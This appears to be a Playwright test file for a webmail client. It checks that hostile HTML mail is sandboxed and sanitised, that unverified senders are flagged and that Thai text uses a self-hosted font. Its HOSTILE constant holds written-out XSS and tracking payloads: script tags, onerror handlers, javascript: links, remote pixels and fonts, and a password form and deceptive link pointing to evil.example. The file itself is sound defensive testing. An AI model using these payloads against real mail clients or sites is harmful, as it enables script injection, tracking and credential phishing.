/// <reference lib="dom" />
/** Reading mail in the desk layout, with the nastiest mail there is. */
import { copyFileSync, mkdirSync, mkdtempSync, readdirSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { expect, type Page, test } from '@playwright/test';
import { eml, jodmai, read, root, rows, signIn } from './mail.ts';
import { ORIGIN } from './settings.ts';

const corpus = join(root, 'test/corpus');

const THAI = 'สวัสดีครับ นัดกินข้าวเย็นวันศุกร์นี้ที่ร้านเดิมนะครับ';

/** Everything a sender might try at once, each thing leaving a mark if it works. */
const HOSTILE = `<html><head>
  <meta http-equiv="refresh" content="0;url=https://evil.example/refresh">
  <base href="https://evil.example/">
  <link rel="stylesheet" href="https://evil.example/sheet.css">
  <style>@import url(https://evil.example/import.css);
    body { background: url(https://evil.example/background.png); }
    @font-face { font-family: x; src: url(https://evil.example/font.woff2); }
    p { font-family: x; }</style>
  <script>parent.document.title = 'pwned'; alert(1)</script>
  </head><body onload="parent.document.title='pwned'">
  <p>Hostile words</p>
  <img src="https://evil.example/pixel.gif" width="1" height="1">
  <img src="x" onerror="parent.document.title='pwned'">
  <img src="//evil.example/protocol-relative.png">
  <img src="/api/me">
  <video poster="https://evil.example/poster.png" src="https://evil.example/v.mp4" autoplay></video>
  <svg onload="alert(2)"><image href="https://evil.example/svg.png"/></svg>
  <iframe src="https://evil.example/frame"></iframe>
  <object data="https://evil.example/object"></object>
  <form action="https://evil.example/post"><input name="password"><button>Send</button></form>
  <table background="https://evil.example/table.png"><tr><td>cell</td></tr></table>
  <div style="background-image: url('https://evil.example/div.png')">styled</div>
  <a href="javascript:parent.document.title='pwned'">run</a>
  <a href="https://evil.example/login">https://bank.example/login</a>
</body></html>`;

function mailbox(): string {
  const directory = mkdtempSync(join(tmpdir(), 'read-'));
  const inbox = join(directory, 'Inbox');
  mkdirSync(inbox);
  mkdirSync(join(directory, 'Junk'));
  for (const name of readdirSync(corpus)) {
    if (name.endsWith('.eml')) copyFileSync(join(corpus, name), join(inbox, name));
  }
  writeFileSync(join(inbox, 'z-thai.eml'), eml('Thai plain', THAI));
  const html = { type: 'text/html' };
  writeFileSync(join(inbox, 'z-thai-html.eml'), eml('Thai html', `<p>${THAI}</p>`, html));
  writeFileSync(
    join(inbox, 'z-thai-name.eml'),
    eml('Thai name', THAI, { from: 'วรรณา <wan@example.com>' }),
  );
  writeFileSync(
    join(inbox, 'z-own-font.eml'),
    eml('Own font', `<p style="font-family: 'Courier New', monospace">${THAI}</p>`, html),
  );
  writeFileSync(join(inbox, 'z-hostile.eml'), eml('Hostile page', HOSTILE, html));
  writeFileSync(
    join(directory, 'Junk', 'forged.eml'),
    eml('Forged invoice', 'Pay now.', { from: 'Ann <billing@example.net>' }),
  );
  return directory;
}

test.describe.configure({ mode: 'serial' });

let imported = false;

/** Signed in, with the mail there; everything the page asks for and any dialog is noted. */
async function open(page: Page) {
  const elsewhere: string[] = [];
  const dialogs: string[] = [];
  // Where requests leave the browser: one the frame's policy refuses never gets this far.
  await page.context().route(/.*/, (route) => {
    const url = route.request().url();
    if (url.startsWith(`${ORIGIN}/`)) return route.continue();
    elsewhere.push(url);
    return route.abort();
  });
  page.on('dialog', (dialog) => {
    dialogs.push(dialog.message());
    void dialog.dismiss();
  });
  await signIn(page);
  if (!imported) {
    // Refused if a spec before this one added it.
    try {
      jodmai('address', 'add', 'me@example.org');
    } catch {}
    jodmai('import', mailbox());
    imported = true;
    await page.reload();
  }
  return { elsewhere, dialogs };
}

test('opening every message runs nothing and asks nothing of anyone else', async ({ page }) => {
  // Every conversation on the server, what the other specs brought in included.
  test.setTimeout(300_000);
  const { elsewhere, dialogs } = await open(page);
  const title = await page.title();
  let opened = 0;
  for (const folder of ['inbox', 'junk']) {
    await page.goto(`/${folder}`);
    await expect(rows(page).first()).toBeVisible();
    const more = page.getByRole('button', { name: 'Load more' });
    // The button goes as the last page arrives, maybe under the pointer.
    while (await more.isVisible()) await more.click({ timeout: 2_000 }).catch(() => {});
    const count = await rows(page).count();
    for (let i = 0; i < count; i++) {
      await rows(page).nth(i).click();
      const reading = page.getByRole('main');
      await expect(reading.getByRole('heading', { level: 2 })).toBeVisible();
      for (const folded of await reading.locator('article button[aria-expanded="false"]').all()) {
        if ((await folded.locator('span').count()) > 1) await folded.click();
      }
      await expect(reading.getByText('Loading…')).toHaveCount(0);
      await expect(reading.getByRole('alert')).toHaveCount(0);
      for (const frame of await reading.locator('iframe').all()) {
        const sandbox = (await frame.getAttribute('sandbox')) ?? 'none';
        expect(sandbox.split(' ')).not.toContain('allow-scripts');
        await expect(frame.contentFrame().locator('body')).toBeAttached();
      }
      opened++;
    }
  }
  expect(opened).toBeGreaterThan(30);
  // Time for anything late: a refresh, a lazy picture.
  await page.waitForLoadState('networkidle');
  expect(elsewhere).toEqual([]);
  expect(dialogs).toEqual([]);
  expect(await page.title()).toBe(title);
  // The watch does see what leaves: a request the app itself could make.
  await page.evaluate(() => {
    new Image().src = 'https://probe.example/p.png';
  });
  await expect.poll(() => elsewhere).toEqual(['https://probe.example/p.png']);
});

test('a hostile page is shown without its tricks, and says where a link goes', async ({ page }) => {
  await open(page);
  await read(page, 'Hostile page');
  const frame = page.locator('iframe').contentFrame();
  await expect(frame.getByText('Hostile words')).toBeVisible();
  for (const tag of [
    'script',
    'iframe',
    'object',
    'form',
    'input',
    'video',
    'svg',
    'base',
    'link',
  ]) {
    await expect(frame.locator(`body ${tag}`), tag).toHaveCount(0);
  }
  await expect(frame.locator('a', { hasText: 'run' })).not.toHaveAttribute('href');
  // Said by the app, outside anything the sender draws.
  await expect(page.getByRole('list', { name: 'Links that go elsewhere' })).toHaveText(
    'A link here says bank.example but goes to evil.example.',
  );
  await expect(frame.locator('a', { hasText: 'bank.example' })).toHaveAttribute(
    'rel',
    'noopener noreferrer',
  );
  await expect(page.getByText('Pictures from elsewhere are not shown')).toBeVisible();
});

test('mail that fails the sender check says so', async ({ page }) => {
  await open(page);
  await page.goto('/junk');
  await read(page, 'Forged invoice');
  await expect(page.getByRole('note')).toContainText('This sender could not be verified');
});

test('Thai mail is set in the looped face from our own server, unless it brings its own', async ({
  page,
}) => {
  const fonts: string[] = [];
  page.context().on('request', (request) => {
    if (request.resourceType() === 'font') fonts.push(request.url());
  });
  await open(page);
  const looped = /^["']?IBM Plex Sans Thai Looped/;
  const family = (element: Element) => getComputedStyle(element).fontFamily;

  // A Thai letter in the round mark beside a name keeps its loops.
  const mark = rows(page).filter({ hasText: 'Thai name' }).getByText('ว', { exact: true });
  expect(await mark.evaluate(family)).toMatch(looped);

  await read(page, 'Thai plain');
  const plain = page.getByRole('main').getByText(THAI).last();
  expect(await plain.evaluate(family)).toMatch(looped);

  await read(page, 'Thai html');
  const words = page.locator('iframe').contentFrame().getByText(THAI);
  expect(await words.evaluate(family)).toMatch(looped);
  await expect
    .poll(() =>
      words.evaluate(async (element) => {
        await element.ownerDocument.fonts.ready;
        return [...element.ownerDocument.fonts].some(
          (face) => face.family.includes('Thai Looped') && face.status === 'loaded',
        );
      }),
    )
    .toBe(true);

  await read(page, 'Own font');
  const own = page.locator('iframe').contentFrame().getByText(THAI);
  expect(await own.evaluate(family)).toMatch(/^["']?Courier New/);

  const loaded = fonts.filter((url) => url.includes('ibm-plex-sans-thai-looped'));
  expect(loaded.length).toBeGreaterThan(0);
  expect(loaded.filter((url) => !url.startsWith(`${ORIGIN}/assets/`))).toEqual([]);
});
